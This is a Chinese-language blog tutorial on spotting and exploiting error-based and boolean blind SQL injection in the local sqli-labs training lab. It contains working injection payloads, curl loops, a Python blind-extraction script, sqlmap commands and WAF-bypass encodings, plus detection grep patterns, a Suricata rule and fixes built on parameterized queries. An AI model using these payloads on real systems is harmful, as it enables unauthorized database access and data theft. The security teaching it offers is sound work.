---
id: 1307
title: SQL 注入全解一：报错注入与布尔盲注的判定流程
date: 2026-11-29
tags: [漏洞原理, SQL注入, MySQL, 2026]
status: published
author: K4
cover: null
---

 报错注入和布尔盲注是 SQL 注入里最基础也最容易判断错的两类。很多人一上来就 `sqlmap` 一把梭，结果连"有没有注入"都没搞清楚。本文讲**判定流程**——怎么从页面响应里一步步确认注入类型，再决定用什么手法。

> 本文为防御/教学导向，所有操作仅限你自己的靶场或已获授权的系统。

## 0x01 前置：搭一个靶场

```bash
# 用 docker 起 sqli-labs（授权靶场）
docker run -d -p 8080:80 --name sqli-labs acgpiano/sqli-labs

# 访问 http://127.0.0.1:8080，先点 "Setup/reset Database"
curl -s http://127.0.0.1:8080/ | head -5
```

## 0x02 第一步：判断是否存在注入

拿一个查询参数 `?id=1`，做四组对照：

```text
?id=1          正常页面（基线）
?id=1'         报错 / 页面异常 → 字符型注入可能性大
?id=1 and 1=1  与基线相同 → 数字型可能
?id=1 and 1=2  页面异常 → 数字型注入确认
?id=1' and '1'='1   与基线相同 → 字符型闭合确认
?id=1' and '1'='2   页面异常 → 字符型注入确认
```

**判定逻辑**：
- `1'` 报错 + `'1'='1` 正常 → 字符型，单引号闭合
- `and 1=2` 异常但无报错 → 布尔盲注
- 页面直接回显 SQL 错误 → 报错注入

用 curl 快速验证：

```bash
BASE="http://127.0.0.1:8080/Less-1/?id="
for p in "1" "1'" "1' and '1'='1" "1' and '1'='2"; do
  code=$(curl -s -o /tmp/resp -w '%{http_code}' "${BASE}${p}")
  len=$(wc -c < /tmp/resp)
  echo "$p -> HTTP $code, body ${len} bytes"
done
```

## 0x03 报错注入（Error-based）

**原理**：故意让数据库报错，把查询结果拼进错误信息里回显。

MySQL 常用 `updatexml` / `extractvalue`：

```sql
' and updatexml(1, concat(0x7e, (select database()), 0x7e), 1)-- -
' and extractvalue(1, concat(0x7e, (select version()), 0x7e))-- -
```

验证：

```bash
curl -s "http://127.0.0.1:8080/Less-1/?id=1' and updatexml(1,concat(0x7e,(select database()),0x7e),1)-- -" | grep -oE '~[^~]+~'
# 输出 ~security~
```

**关键点**：
- `0x7e` 是 `~`，用来分隔回显内容
- `updatexml` 第二个参数必须是合法 XPath，非法时报错并回显
- 报错信息通常有长度限制（32 字符），长内容用 `substr()` 分段

## 0x04 布尔盲注（Boolean-based blind）

**原理**：页面不回显数据也不报错，但**真/假条件会导致页面内容不同**。通过逐字符猜解获取数据。

三步走：

**① 判断长度**

```sql
' and length(database())=8-- -
```

HTTP 请求：

```bash
curl -s "http://127.0.0.1:8080/Less-8/?id=1' and length(database())=8-- -" \
  | grep -q "You are in" && echo "长度=8" || echo "长度≠8"
```

**② 逐字符猜解**

```sql
' and substr(database(),1,1)='s'-- -
' and ascii(substr(database(),1,1))=115-- -
```

用 ascii 码避免了引号转义问题：

```bash
# 二分法猜第一个字符的 ascii 值
for i in $(seq 32 126); do
  r=$(curl -s "http://127.0.0.1:8080/Less-8/?id=1' and ascii(substr(database(),1,1))=$i-- -")
  echo "$r" | grep -q "You are in" && { echo "第1字符 ascii=$i ($(printf "\\$(printf '%03o' $i)"))"; break; }
done
```

**③ 自动化脚本（Python）**

```python
import requests

URL = "http://127.0.0.1:8080/Less-8/"
TRUE_MARK = "You are in"

def blind_query(condition):
    r = requests.get(URL, params={"id": "1' and %s-- -" % condition})
    return TRUE_MARK in r.text

def get_database():
    # 先求长度
    n = 0
    for i in range(1, 50):
        if blind_query("length(database())=%d" % i):
            n = i; break
    # 再逐字符二分
    result = ""
    for pos in range(1, n + 1):
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            if blind_query("ascii(substr(database(),%d,1))>%d" % (pos, mid)):
                lo = mid + 1
            else:
                hi = mid
        result += chr(lo)
    return result

print("database() =", get_database())
```

运行：

```bash
pip install requests
python3 blind.py
# database() = security
```

## 0x05 自动化工具（sqlmap）

手工理解原理后，用 sqlmap 提效：

```bash
# 基础检测
sqlmap -u "http://127.0.0.1:8080/Less-8/?id=1" --batch

# 指定 technique：B=布尔盲注, E=报错注入
sqlmap -u "http://127.0.0.1:8080/Less-8/?id=1" --technique=BE --dbs --batch

# 拿当前库的表
sqlmap -u "http://127.0.0.1:8080/Less-8/?id=1" -D security --tables --batch
```

参数说明：
- `--batch`：非交互，自动选默认
- `--technique=BE`：只测布尔盲注和报错注入，减少噪音
- `--level` / `--risk`：提高测试强度（**仅限授权靶场**）

## 0x06 检测与防御

**防守方怎么发现这类攻击？**

1. **WAF 规则**：匹配 `union select`、`sleep(`、`benchmark(`、`updatexml(`、`extractvalue(` 等关键词
2. **日志检索**（Nginx）：

```bash
# 找 SQL 注入特征
grep -iE 'union\+select|updatexml|extractvalue|sleep\(|benchmark\(' /var/log/nginx/access.log | head -20

# 找异常的重复请求（盲注特征：同一 URL 大量相近参数）
awk '{print $7}' /var/log/nginx/access.log | sed 's/id=[0-9]*//' | sort | uniq -c | sort -rn | head
```

3. **Suricata 规则示例**：

```suricata
alert http any any -> any any (msg:"SQLi updatexml attempt"; \
  http.uri; content:"updatexml"; nocase; sid:20261101; rev:1;)
```

**根治方案**：
- 参数化查询 / 预编译语句（**唯一可靠方案**）
- 最小权限数据库账号
- 关闭详细错误信息回显
- WAF 作为纵深防御，不能替代代码修复

## 0x07 常见坑

1. **注释符选错**：MySQL 用 `-- `（后面有空格）或 `#`，`/**/` 有时也行。URL 里要编码成 `--+` 或 `%23`。
2. **盲注判断误判**：页面内容差异可能来自其它因素（广告、时间戳）。用**多次请求取稳定特征**。
3. **报错信息被吞**：应用把数据库错误包装成通用错误页，报错注入失效，转布尔盲注。
4. **waf 过滤单引号**：试试宽字节 `%bf%27`、双重 URL 编码 `%2527`、或者数字型不需要引号。
5. **sqlmap 误报**：默认 level 会测一堆 payload，可能触发大量日志。授权测试也要控制频率。

## 0x08 小结

判定流程就三步：**先看报错定类型 → 再用真假条件定手法 → 最后自动化提效**。报错注入快但依赖错误回显，布尔盲注慢但适用面广。理解了原理，sqlmap 才是工具而不是黑盒。

## 0x09 参考

- OWASP SQL Injection：https://owasp.org/www-community/attacks/SQL_Injection
- sqli-labs：https://github.com/Audi-1/sqli-labs
- sqlmap 文档：https://sqlmap.org/

> 本文用于防御研究、检测工程与安全教学。请勿对未授权系统使用。
